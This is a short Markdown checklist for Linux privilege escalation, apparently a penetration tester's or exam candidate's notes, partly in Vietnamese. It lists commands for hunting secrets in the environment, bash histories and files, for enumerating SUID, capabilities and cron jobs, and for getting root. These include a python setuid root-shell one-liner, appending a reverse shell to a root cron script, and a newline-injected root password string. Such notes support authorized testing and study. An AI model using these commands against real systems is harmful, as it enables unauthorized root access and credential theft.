
- [ ] `su <user>`
- [ ] `su -`
#### Context
- [ ] `whoami && id && hostname`
- [ ] `uname -a && cat /etc/os-release`
- [ ] `env | grep -i "pass\|key\|secret\|token"`
- [ ] `cat ~/.bash_history; cat /home/*/.bash_history 2>/dev/null`

#### Sudo
- [ ] `sudo -l`
	-> search GTFObins
- [ ] `sudo --version`
	
#### SUID
- [ ] `find / -perm -4000 -type f 2>/dev/null | xargs ls -la`

#### Capabilities
- [ ] `getcap -r / 2>/dev/null`
cap_setuid+ep → `python3 -c "import os; os.setuid(0); os.system('/bin/bash')"`

#### Cron Jobs 
- [ ] `cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.hourly/`
- [ ] `./pspy64`
Writable script run as root → append revshell
Wildcard (tar/rsync) → wildcard injection

#### Group
- [ ] id
#### Find
- [ ] `find / -type f -name '*.kdbx' 2>/dev/null`
- [ ] `find / -type f \( -name "proof.txt" -o -name "local.txt" \) 2>/dev/null`
- [ ] `find / -type d -iname "*management*" 2>/dev/null`
		Tìm trong home , var
- [ ] `grep -rinIE "password|passwd|pwd|credential" /var/ 2>/dev/null`
- [ ] `find / -group adm -readable 2>/dev/null`
- [ ] `echo -e "james:Abcdefghijklmnop\x0A\x0Aroot:NewPass123!"`

- [ ] `cat /etc/mysql/mariadb.conf.d/50-server.cnf`
- [ ] `cat /etc/mysql/my.cnf`
- [ ] `tìm [mysqld] và sửa user=sql thành user=root`
- [ ] 